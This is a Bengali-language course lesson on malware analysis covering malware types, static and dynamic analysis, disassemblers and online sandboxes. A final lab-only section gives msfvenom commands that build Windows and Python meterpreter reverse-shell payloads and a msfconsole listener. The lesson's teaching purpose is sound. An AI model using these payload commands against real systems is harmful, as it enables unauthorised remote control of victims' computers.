# ক্লাস ২৭: ম্যালওয়্যার অ্যানালাইসিস 🦠

## 📌 এই ক্লাসে যা শিখবেন

- ম্যালওয়্যারের প্রকারভেদ
- Static ও Dynamic Analysis
- বিশ্লেষণ টুলস ও Sandbox
- Reverse Engineering বেসিকস

---

## ১. ম্যালওয়্যার প্রকারভেদ

| ধরন            | বর্ণনা                                |
| -------------- | ------------------------------------- |
| **Virus**      | ফাইলে সংযুক্ত হয়ে ছড়ায়             |
| **Worm**       | নিজে নিজে নেটওয়ার্কে ছড়ায়          |
| **Trojan**     | দরকারি সফটওয়্যারের ছদ্মবেশে          |
| **Ransomware** | ফাইল এনক্রিপ্ট করে মুক্তিপণ দাবি      |
| **Spyware**    | গোপনে তথ্য সংগ্রহ                     |
| **Adware**     | অবাঞ্ছিত বিজ্ঞাপন দেখানো              |
| **Rootkit**    | OS লেভেলে লুকিয়ে থাকা                |
| **Keylogger**  | কীবোর্ড ইনপুট রেকর্ড                  |
| **Botnet**     | কম্পিউটার নেটওয়ার্ক রিমোটলি কন্ট্রোল |
| **RAT**        | Remote Access Trojan                  |
| **Fileless**   | ডিস্কে লেখে না, মেমোরিতে চলে          |

---

## ২. Static Analysis (কোড রান না করে বিশ্লেষণ)

```bash
# ফাইল ইনফো
file malware.exe
strings malware.exe | less         # Readable strings
strings -n 10 malware.exe          # ১০+ ক্যারেক্টার

# Hash - VirusTotal এ চেক
md5sum malware.exe
sha256sum malware.exe
# virustotal.com এ hash সাবমিট

# PE Header Analysis
pestudio malware.exe               # Windows PE analysis
peframe malware.exe

# Import বিশ্লেষণ
# সন্দেহজনক API calls:
# CreateRemoteThread → Process injection
# VirtualAllocEx → Memory allocation
# WriteProcessMemory → Memory write
# URLDownloadToFile → ফাইল ডাউনলোড
# RegSetValueEx → Registry modification
```

### Disassembly

```
টুলস:
├── Ghidra (ফ্রি, NSA তৈরি) → ⭐ রেকমেন্ডেড
├── IDA Pro (প্রফেশনাল, ব্যয়বহুল)
├── IDA Free (সীমিত ভার্সন)
├── radare2 / Cutter (ফ্রি, ওপেন সোর্স)
└── x64dbg (ডিবাগার)
```

---

## ৩. Dynamic Analysis (রান করে বিশ্লেষণ)

```
⚠️ সবসময় Isolated VM এ করুন!

টুলস:
├── Process Monitor (ProcMon) → ফাইল, রেজিস্ট্রি, নেটওয়ার্ক activity
├── Process Explorer → প্রসেস বিশ্লেষণ
├── Wireshark → নেটওয়ার্ক ট্রাফিক ক্যাপচার
├── Regshot → রেজিস্ট্রি পরিবর্তন তুলনা
├── TCPView → নেটওয়ার্ক কানেকশন
└── Fakenet-NG → নেটওয়ার্ক সিমুলেশন

পদ্ধতি:
১. Clean VM snapshot নিন
২. মনিটরিং টুলস চালু করুন
৩. ম্যালওয়্যার execute করুন
৪. কী পরিবর্তন হলো পর্যবেক্ষণ করুন
    ├── নতুন ফাইল তৈরি?
    ├── রেজিস্ট্রি পরিবর্তন?
    ├── নেটওয়ার্ক কানেকশন?
    ├── নতুন প্রসেস?
    └── DNS queries?
৫. Findings ডকুমেন্ট করুন
৬. Snapshot থেকে restore করুন
```

---

## ৪. অনলাইন Sandbox

```
ফ্রি Online Sandboxes:
├── Any.run (any.run) → ইন্টার‌্যাক্টিভ
├── Hybrid Analysis (hybrid-analysis.com)
├── VirusTotal (virustotal.com)
├── Joe Sandbox (joe-sandbox.com)
└── Tria.ge (tria.ge)
```

---

## ৫. ম্যালওয়্যার তৈরি (শিক্ষামূলক — শুধু ল্যাবে!)

```bash
# Msfvenom দিয়ে Payload
# Windows reverse shell
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.56.101 LPORT=4444 -f exe -o payload.exe

# Python reverse shell
msfvenom -p python/meterpreter/reverse_tcp LHOST=192.168.56.101 LPORT=4444 -f raw -o shell.py

# Listener সেটআপ
msfconsole
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.56.101
set LPORT 4444
run
```

---

## ✅ চেকলিস্ট

- [ ] ম্যালওয়্যার প্রকারভেদ জানি
- [ ] Static analysis (strings, PE header) করতে পারি
- [ ] Dynamic analysis (sandbox) করতে পারি
- [ ] Ghidra বেসিকস বুঝি
- [ ] msfvenom দিয়ে payload তৈরি করতে পারি

---

[⬅️ আগের ক্লাস](class-26.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ২৮ — সোশ্যাল ইঞ্জিনিয়ারিং](class-28.md)
